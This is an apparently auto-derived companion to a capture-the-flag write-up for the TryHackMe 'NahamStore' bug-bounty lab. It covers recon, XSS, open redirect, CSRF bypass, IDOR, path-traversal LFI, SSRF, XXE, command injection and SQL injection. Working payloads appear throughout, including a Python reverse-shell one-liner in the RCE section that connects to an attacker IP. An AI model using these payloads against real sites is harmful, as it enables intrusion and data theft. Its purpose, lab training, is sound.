# NahamStore

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E8BD27C21C3299A1`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: NahamStore.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/NahamStore.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room you will learn the basics of bug bounty hunting and web application hacking

## Concept

In this room you will learn the basics of bug bounty hunting and web application hacking

## Objective

Reproduce the documented solution for NahamStore and recover the flag.

## Prerequisites

- To start the challenge you'll need to add an entry into your /etc/hosts or c:\windows\system32\drivers\etc\hosts file pointing to your deployed TryHackMe box. For Example: MACHINE_IP nahamstore.thm When enumerating subdomains you should perform it against the nahamstore.com domain. When you find a subdomain you'll need to add an entry into your /etc/hosts or c:\windows\system32\drivers\etc\hosts f Install: go install github.com/hahwul/dalfox/v2@latest

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon
- XSS
- Open Redirect
- CSRF

## Tools

nmap, gobuster, ffuf, dirb, burpsuite, sqlmap, curl, netcat, python, strings, file, john, openssl, git, docker, amass

## Phases

### recon: Recon

Using a combination of subdomain enumeration, brute force, content discovery and fuzzing find all the subdomains you can and answer the below questions. Answer the questions below Jimmy Jones SSN _Social Security number_ (_SSN_) 521-61-6392*

**Expected:** There are nice books to learn bug bounty
https://github.com/m0chan/BugBounty/blob/master/Bug%20Bounty%20Playbook.pdf
https://github.com/akr3ch/BugBountyBooks

┌──(witty㉿kali)-[~/Downloads]
└─$ tail /etc/hosts

#{target_ip} lundc.lunar.eruca.com lundc lunar-LUNDC-CA lunar.eruca

#127.0.0.1 irc.cct
{target_ip} cdn.tryhackme.loc
{target_ip} external.pypi-server.loc
{target_ip} cybercrafted.thm admin.cybercrafted.thm store.cybercrafted.thm www.cybercrafted.thm
{target_ip} wekor.thm site.wekor.thm
{target_ip} cmess.thm dev.cmess.thm server.cmess.thm sql.cmess.thm backup.cmess.thm
{target_ip} something.nahamstore.thm

If you're reading this you need to add www.nahamstore.thm and nahamstore.thm to your hosts file pointing to something.nahamstore.thm

┌──(witty㉿kali)-[~/Downloads]
└─$ tail /etc/hosts

#{target_ip} lundc.lunar.eruca.com lundc lunar-LUNDC-CA lunar.eruca

#127.0.0.1 irc.cct
{target_ip} cdn.tryhackme.loc
{target_ip} external.pypi-server.loc
{target_ip} cybercrafted.thm admin.

### analysis: XSS

We've put quite a few XSS vulnerabilities into the web application. See if you can find them all and answer the questions below. Answer the questions below Enter an URL ( including parameters ) of an endpoint that is vulnerable to XSS http://marketing.nahamstore.thm/?error* What HTTP header can be used to create a Stored XXS User-Agent* What HTML tag needs to be escaped on the product page to get the XSS to work? title* What JavaScript variable needs to be escaped to get the XSS to work? search*

**Expected:** http://marketing.nahamstore.thm/8d1952ba2b3c6dcd76236f090ab8642c

replace c with whatever

we found http://marketing.nahamstore.thm/?error

or using arjun

https://github.com/s0md3v/Arjun

┌──(witty㉿kali)-[~/bug_hunter/Endpoints]
└─$ arjun -u http://marketing.nahamstore.thm
    _
   /_| _ '
  (  |/ /(//) v2.2.1
      _/      

[*] Probing the target for stability
[*] Analysing HTTP response for anomalies
[*] Analysing HTTP response for potential parameter names
[*] Logicforcing the URL endpoint
[✓] parameter detected: error, based on: body length
[+] Parameters found: error

http://marketing.nahamstore.thm/?error=Campaign+Not+Found

http://marketing.nahamstore.thm/?error=%3Cscript%3Ealert(document.domain)%3C/script%3E

marketing.nahamstore.thm

http://marketing.nahamstore.thm/?error=%3Cscript%3Ealert(window.origin)%3C/script%3E

http://marketing.nahamstore.thm

https://medium.com/@sherlock297/install-dalfox-on-kali-linux-fadcfc3a6634

sudo su
go install github.com/hahwul/dalfox/v2@lat

### analysis: Open Redirect

Find two URL parameters that produce an Open Redirect Answer the questions below Open Redirect One r* Open Redirect Two redirect_url*

**Expected:** ┌──(witty㉿kali)-[~/bug_hunter/XSStrike]
└─$ arjun -u http://nahamstore.thm/
    _
   /_| _ '
  (  |/ /(//) v2.2.1
      _/      

[*] Probing the target for stability
[*] Analysing HTTP response for anomalies
[*] Analysing HTTP response for potential parameter names
[+] Heuristic scanner found 1 parameter: q
[*] Logicforcing the URL endpoint
[✓] parameter detected: r, based on: http code
[✓] parameter detected: q, based on: body length
[+] Parameters found: r, q

we found 2 params

http://nahamstore.thm/?q=https://www.google.com

https://www.google.com (written in search)

now test with r param

http://nahamstore.thm/?r=https://www.google.com

we were redirected to google :)

http://nahamstore.thm/account/addressbook?redirect_url=/basket

look here redirect_url let's test

http://nahamstore.thm/account/addressbook?redirect_url=https://www.google.com

after pressing add address

we were redirected to google :)

here the same at the time of register and login

http://nahamstore.thm/regis

### analysis: CSRF

It's possible to change other users data just by getting them to visit a website you've crafted. Explore the web apps forms to find what could be vulnerable to a CSRF attack. Answer the questions below What URL has no CSRF protection http://nahamstore.thm/account/settings/password* What field can be removed to defeat the CSRF protection csrf_protect* What simple encoding is used to try and CSRF protect a form base64*

**Expected:** First we need to sign in and look for change email or pass and see if there's a CRRF token

http://nahamstore.thm/account/settings
http://nahamstore.thm/account/settings/email
Email Changed

let's intercept with burp

POST /account/settings/email HTTP/1.1

Host: nahamstore.thm

Upgrade-Insecure-Requests: 1

csrf_protect=eyJkYXRhIjoiZXlKMWMyVnlYMmxrSWpvMExDSjBhVzFsYzNSaGJYQWlPaUl4TmpjNU5ERTNOVGM0SW4wPSIsInNpZ25hdHVyZSI6IjI4MzcwZDAyYmIzODc3MmQ3MTBmNTU4ODZmOWFhMzRhIn0%3D&change_email=a1%40gmail.com

we can remove csrf_protect to bypass it

like this

POST /account/settings/email HTTP/1.1

Host: nahamstore.thm
...
change_email=a12%40gmail.com

Email Changed

:)

we can also generate a PoC CSRF

  

  

  history.pushState('', '', '/')

### analysis: IDOR

In the web application, you'll find two IDOR vulnerabilities that allow you to read other users information. 1) An existing user has an address in New York, find the first line of the address. 2) The date and time of order ID 3 Answer the questions below First Line of Address 160 Broadway* Order ID 3 date and time 22/02/2021 11:42:13*

**Expected:** My favourite vuln :)

First add to target/scope (host: nahamstore) 

GET /returns/1?auth=c4ca4238a0b923820dcc509a6f75849b HTTP/1.1

from md5 c4ca4238a0b923820dcc509a6f75849b is 1

and let's check others

GET /returns/2?auth=c81e728d9d4c2f636f067f89cc14862c HTTP/1.1

Show response in browser

Status: Awaiting Decision
Order Number: 2
Return Reason: Wrong Size

GET /returns/3?auth=eccbc87e4b5ce2fe28308fd9f2a7baf3 HTTP/1.1

HTTP/1.1 404 Not Found

uhmm seems not IDOR

let's check orders

http://nahamstore.thm/account/orders/4

GET /account/orders/5 HTTP/1.1

HTTP/1.1 302 Found  (Follow redirection press)

Id 	Order Name 	Order Items 	Order Total
00004 	Mr h1hi h1hi 	1 	15.00

is my order 4 and we don't get order 5

Request

POST /basket HTTP/1.1

Host: nahamstore.thm

address_id=1&card_no=1234123412341234

Response
HTTP/1.1 302 Found  (Follow redirection press)

Shipping Address
Mr Charles Cook
4754 Swick Hill Street
Harahan
Louisiana
70123
Order Details
Order Id: 6
Order Date: 21/03/202

### analysis: Local File Inclusion

Somewhere in the application is an endpoint which allows you to read local files. We've placed a document at /lfi/flag.txt for you to find the contents. Answer the questions below LFI Flag {<REDACTED_HASH>}*

**Expected:** Check endpoints of images

open image in a new tab

http://nahamstore.thm/product/picture/?file=cbf45788a7c3ff5c2fab3cbe740595d4.jpg

GET /product/picture/?file=../../../../../etc/passwd HTTP/1.

File does not exist

bypassing

GET /product/picture/?file=....//....//....//....//....//etc/passwd HTTP/1.1

You not not have permission to view this file

check flag

GET /product/picture/?file=....//....//....//....//....//lfi/flag.txt HTTP/1.1

{7ef60e74b711f4c3a1fdf5a131ebf863}

using ffuf

┌──(witty㉿kali)-[~/bug_hunter/Endpoints]
└─$ locate LFI    
/usr/share/seclists/Fuzzing/LFI
/usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.tx

┌──(witty㉿kali)-[~/bug_hunter/Endpoints]
└─$ ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -u "http://nahamstore.thm/product/picture/?file=FUZZ" -fs 19

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\

### analysis: SSRF

The application has an SSRF vulnerability, see how you can exploit it to view an API that shouldn't be available. Answer the questions below Credit Card Number For Jimmy Jones 5190216301622131*

**Expected:** look for domains

GET /register?redirect_url=127.0.0.1 HTTP/1.1

3420 bytes the same val doing another payloads maybe is whitelisting just accepting nahamstore.thm

Request
POST /stockcheck HTTP/1.1
...
product_id=2&server=stock.nahamstore.thm

Response
{"id":2,"name":"Sticker Pack","stock":293}

product_id=2&server=stock.nahamstore.thm@stock.nahamstore.thm#

{"server":"stock.nahamstore.thm","endpoints":[{"url":"\/product"}]}

product_id=2&server=stock.nahamstore.thm@stock.nahamstore.thm/product#

{"items":[{"id":1,"name":"Hoodie + Tee","stock":56,"endpoint":"\/product\/1"},{"id":2,"name":"Sticker Pack","stock":293,"endpoint":"\/product\/2"}]}

product_id=2&server=stock.nahamstore.thm@localhost

NahamStore - 404 Page Not Found

so let's add a comment

product_id=2&server=stock.nahamstore.thm@localhost#

NahamStore - Home

Now we need to found and API endpoint

┌──(witty㉿kali)-[~/bug_hunter/Endpoints]
└─$ locate seclists | grep dns
/usr/share/seclists/Discovery/DNS/dns-Jhaddix.txt

pro

### analysis: XXE

Somewhere in the application. there is an endpoint that is vulnerable to an XXE attack. You can use this vulnerability to retrieve files on the server. We've hidden a flag in /flag.txt to find. Answer the questions below XXE Flag {<REDACTED_HASH>}* Blind XXE Flag {<REDACTED_HASH>}*

**Expected:** look for xml

POST /product/1 HTTP/1.1

HTTP/1.1 401 Unauthorized
["Missing header X-Token"]

Let's use turbo intruder (Extensions send to turbo intruder)

┌──(witty㉿kali)-[~/bug_hunter/Endpoints]
└─$ locate seclists | grep param
/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt

┌──(witty㉿kali)-[~/bug_hunter/Endpoints]
└─$ more /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt | wc -l
6453

Here replace it

for word in open('/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt'):

and %s

POST /product/1?%s HTTP/1.1

Attack 

POST /product/1?xml HTTP/1.1

HTTP/1.1 400 Bad Request

Server: nginx/1.14.0 (Ubuntu)

Date: Wed, 22 Mar 2023 22:30:25 GMT

Content-Type: application/xml; charset=utf-8

Transfer-Encoding: chunked

Connection: keep-alive

Invalid XML supplied

send to repeater

Request:
POST /product/1?xml HTTP/1.1

Host: stock.nahamstore.thm

Accept: text/html,application/xhtml+xm

### exploitation: RCE

Find ways to run commands on the webserver. You'll find the flags in /flag.txt Answer the questions below First RCE flag {<REDACTED_HASH>}* Second RCE flag {<REDACTED_HASH>}*

**Expected:** POST /pdf-generator HTTP/1.1
what=order&id=4;whoami

Cannot find order: 4;whoami

https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection

┌──(witty㉿kali)-[~/bug_hunter/xxeserv]
└─$ w'h'o'am'i
witty

encode url

what=order&id=4%3bw'h'o'am'i

not work

&& , ; , $() , ||, ` (maybe Blind RCE)

what=order&id=4$(whoami)

Cannot find order: 4www-data

I did it, let's get flag then a revshell

what=order&id=4$(ls)

Cannot find order: 4cssindex.phpjsrobots.txtuploads

what=order&id=4$(find / -type f -name flag.txt 2>/dev/null)

Cannot find order: 4/lfi/flag.txt/flag.txt

now getting a revshell

what=order&id=4$(which python3)

Cannot find order: 4/usr/bin/python3

what=order&id=4$(python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1338));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")')

another way

what=order&id=4`python3 -c 'import socket,subproc

### exploitation: SQL Injection

There are 2 SQL Injection vulnerabilities somewhere in the NahamStore domain. One will return data to the page and the other is blind. The flags can be found in the database tables called sqli_one & sql_two in the column name flag. Answer the questions below Flag 1 {<REDACTED_HASH>}* Flag 2 ( blind ) {<REDACTED_HASH>}* [[Tempest]]

**Expected:** https://github.com/eslam3kl/SQLiDetector

┌──(witty㉿kali)-[~/bug_hunter/SQLiDetector]
└─$ echo "http://testphp.vulnweb.com/artists.php?artist=1" > test
                                                                                                                   
┌──(witty㉿kali)-[~/bug_hunter/SQLiDetector]
└─$ python3 sqlidetector.py -f test -w 10                        
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-
|S|Q|L|i| |D|e|t|e|c|t|o|r|
| Coded By: Eslam Akl @eslam3kll & Khaled Nassar @knassar702
| Version: 1.0.0
| Blog: eslam3kl.medium.com
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-
>>>  http://testphp.vulnweb.com/artists.php?artist='123  Warning.*?\Wmysqli?_
>>>  http://testphp.vulnweb.com/artists.php?artist=`)123  Warning.*?\Wmysqli?_
>>>  http://testphp.vulnweb.com/artists.php?artist=')123"123  Warning.*?\Wmysqli?_
>>>  http://testphp.vulnweb.com/artists.php?artist=''123  Warning.*?\Wmysqli?_
>>>  http://testphp.vulnweb.com/artists.php?artist='))123  Warning.*?\Wmysqli?_
>>>  http://testphp.vulnweb

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `NahamStore.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/NahamStore.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
